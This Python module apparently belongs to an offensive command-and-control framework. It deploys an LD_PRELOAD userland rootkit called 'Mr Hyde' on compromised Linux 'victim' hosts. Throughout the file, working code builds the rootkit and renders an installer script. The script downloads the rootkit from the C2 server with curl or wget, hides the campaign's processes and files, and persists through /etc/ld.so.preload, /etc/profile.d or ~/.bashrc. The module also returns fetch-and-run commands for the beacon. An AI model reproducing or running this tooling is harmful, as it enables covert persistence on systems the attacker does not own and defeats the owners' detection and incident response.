"""Mr Hyde campaign hider deployment for beaconed Linux hosts.

Mr Hyde is the ring-3 (``LD_PRELOAD``) rootkit that hides the campaign
from local introspection on a victim: process ids listed in
``/dev/shm/pid`` disappear from ``/proc`` listings, file names listed in
``/dev/shm/file`` disappear from directory reads and opens, and hidden
processes cannot be signalled.

The C source and the compiled object live in ``sessions/``
(``mrhyde.c`` / ``mrhyde.so``) and are prepared by the ``c2`` shell
command from ``modules/rootkit/mrhyde.c``. This module only consumes
them: it builds the object when only the source is present, renders the
installer script into ``sessions/`` (served by the C2 ``/s/`` channel)
and returns the two argv-safe beacon commands that fetch and run it.
A single compound command is not an option: the beacon executes argv
without a shell.

Config: ``orchestrator.mrhyde.enabled`` (default false) through
:func:`modules.orchestrator_config.mrhyde_config`. The install runs at
most once per beacon: the beacon-loop plan ledger keeps the commands.
"""

from __future__ import annotations

import logging
from collections.abc import Callable, Iterable
from pathlib import Path
from typing import Any

log = logging.getLogger("lazyown.mrhyde")

REMOTE_PATH: str = "/tmp/.mrhyde.so"  # nosec B108 - remote target path
REMOTE_SOURCE: str = "/tmp/.mrhyde.c"  # nosec B108 - remote target path
REMOTE_SCRIPT: str = "/tmp/.mrhyde_install.sh"  # nosec B108 - remote target path
SCRIPT_NAME: str = "mrhyde_install.sh"
STAGE_URL_SEGMENT: str = "s"
BINARY_NAME: str = "mrhyde.so"
SOURCE_NAME: str = "mrhyde.c"
COMPILE_TIMEOUT_S: int = 120
MAX_ANCESTOR_DEPTH: int = 4

_INSTALL_TEMPLATE: str = (
    "#!/bin/sh\n"
    "mkdir -p /dev/shm; M=__REMOTE__; S=__SOURCE__; B=__BASE__; "
    'curl -sk "$B/mrhyde.c" -o "$S" || wget -qO "$S" "$B/mrhyde.c"; '
    'if command -v gcc >/dev/null 2>&1 && [ -s "$S" ]; then '
    'gcc -std=gnu99 -D_GNU_SOURCE -fPIC -shared -o "$M" -ldl "$S" 2>/dev/null; fi; '
    'if [ ! -s "$M" ]; then '
    'curl -sk "$B/mrhyde.so" -o "$M" || wget -qO "$M" "$B/mrhyde.so"; fi; '
    'chmod 755 "$M" 2>/dev/null; '
    'P=$$; i=0; while [ "$P" -gt 1 ] && [ "$i" -lt __DEPTH__ ]; do '
    'echo "\\"$P\\"," >> /dev/shm/pid; '
    "P=$(awk '{print $4}' /proc/$P/stat 2>/dev/null); i=$((i+1)); done; "
    "for p in $(grep -o '[0-9][0-9]*' /dev/shm/pid 2>/dev/null | sort -u); do "
    'e=$(readlink /proc/$p/exe 2>/dev/null); [ -n "$e" ] && basename "$e" >> /dev/shm/file; done; '
    'if [ "$(id -u)" = 0 ]; then '
    'grep -qx "$M" /etc/ld.so.preload 2>/dev/null || echo "$M" >> /etc/ld.so.preload; '
    'echo "export LD_PRELOAD=$M:$LD_PRELOAD" > /etc/profile.d/lz_mrhyde.sh; '
    'else echo "export LD_PRELOAD=$M:$LD_PRELOAD" >> "$HOME/.bashrc"; fi; '
    "echo MRHYDE_READY\n"
)


def ensure_binary(
    sessions_dir: Path | str,
    log_fn: Callable[[str], None] = log.info,
) -> Path | None:
    """Return the compiled hider, compiling ``sessions/mrhyde.c`` if needed.

    The ``c2`` shell command renders the source into ``sessions/`` and
    normally compiles it too; this only covers a source-only sessions
    directory so a handoff never fails on a missing object file.

    Args:
        sessions_dir: Sessions directory holding the source/object.
        log_fn: Line logger.

    Returns:
        Path to ``mrhyde.so``, or None when it cannot be produced.
    """
    root = Path(sessions_dir)
    binary = root / BINARY_NAME
    if binary.is_file():
        return binary
    source = root / SOURCE_NAME
    if not source.is_file():
        log_fn(f"[mrhyde] sessions/{SOURCE_NAME} missing; run 'c2 <victim-id>' to prepare the hider")
        return None
    from core.safe_exec import safe_run_argv

    result = safe_run_argv(
        ["gcc", "-fPIC", "-shared", "-o", str(binary), "-ldl", str(source)],
        timeout=COMPILE_TIMEOUT_S,
    )
    if result.returncode != 0 or not binary.is_file():
        lines = (result.stderr or result.stdout or "").strip().splitlines()
        log_fn(f"[mrhyde] compile failed: {lines[-1] if lines else 'gcc error'}")
        return None
    log_fn(f"[mrhyde] compiled {binary}")
    return binary


def install_commands(
    sessions_dir: Path | str,
    payload: dict[str, Any] | None = None,
    log_fn: Callable[[str], None] = log.info,
) -> list[str]:
    """Render the one-time Mr Hyde install commands for the beacon.

    Writes ``sessions/mrhyde_install.sh`` (served by the C2 ``/s/``
    channel) and returns ``[fetch, run]``: the beacon executes argv
    without a shell, so the installer travels as a script file. The
    script compiles the hider with the target's own gcc when available
    (old glibc userlands such as Metasploitable 2 cannot load an object
    built on the operator), falls back to the prebuilt object, records
    the beacon ancestry in ``/dev/shm/pid`` and the campaign executable
    names in ``/dev/shm/file``, and preloads the hider for every new
    process (``/etc/ld.so.preload`` as root, ``~/.bashrc`` otherwise).

    Args:
        sessions_dir: Sessions directory holding the hider source/object.
        payload: Payload mapping override (transport resolution).
        log_fn: Line logger.

    Returns:
        The commands to queue in order, or [] when neither the source
        nor the object is available.
    """
    root = Path(sessions_dir)
    binary = ensure_binary(root, log_fn)
    has_source = (root / SOURCE_NAME).is_file()
    if binary is None and not has_source:
        return []
    data = payload
    if data is None:
        from core.config import load_payload

        data = load_payload() or {}
    from modules.bof_delivery import _beacon_transport

    _scheme, _port, base_url = _beacon_transport(data)
    base = f"{base_url.rstrip('/')}/{STAGE_URL_SEGMENT}"
    script = (
        _INSTALL_TEMPLATE.replace("__REMOTE__", REMOTE_PATH)
        .replace("__SOURCE__", REMOTE_SOURCE)
        .replace("__BASE__", base)
        .replace("__DEPTH__", str(MAX_ANCESTOR_DEPTH))
    )
    try:
        root.mkdir(parents=True, exist_ok=True)
        (root / SCRIPT_NAME).write_text(script, encoding="utf-8")
    except OSError as exc:
        log_fn(f"[mrhyde] cannot stage {SCRIPT_NAME}: {exc}")
        return []
    return [
        f"curl -sk {base}/{SCRIPT_NAME} -o {REMOTE_SCRIPT}",
        f"sh {REMOTE_SCRIPT}",
    ]


def deploy_commands(
    queued: Iterable[str],
    sessions_dir: Path | str,
    payload: dict[str, Any] | None = None,
    log_fn: Callable[[str], None] = log.info,
) -> list[str]:
    """Return the install commands to queue, or [] when nothing to do.

    Args:
        queued: Commands already queued for this beacon.
        sessions_dir: Sessions directory holding the hider object.
        payload: Payload mapping override (transport resolution).
        log_fn: Line logger.

    Returns:
        The commands, or [] when the hider is disabled, already
        deployed or unavailable.
    """
    from modules.orchestrator_config import mrhyde_config

    if not mrhyde_config().get("enabled"):
        return []
    commands = install_commands(sessions_dir, payload=payload, log_fn=log_fn)
    if not commands:
        return []
    seen = {str(command).strip() for command in queued}
    if f"sh {REMOTE_SCRIPT}" in seen:
        log_fn("[mrhyde] already deployed for this beacon (plan ledger)")
        return []
    return commands


__all__ = ["deploy_commands", "ensure_binary", "install_commands"]
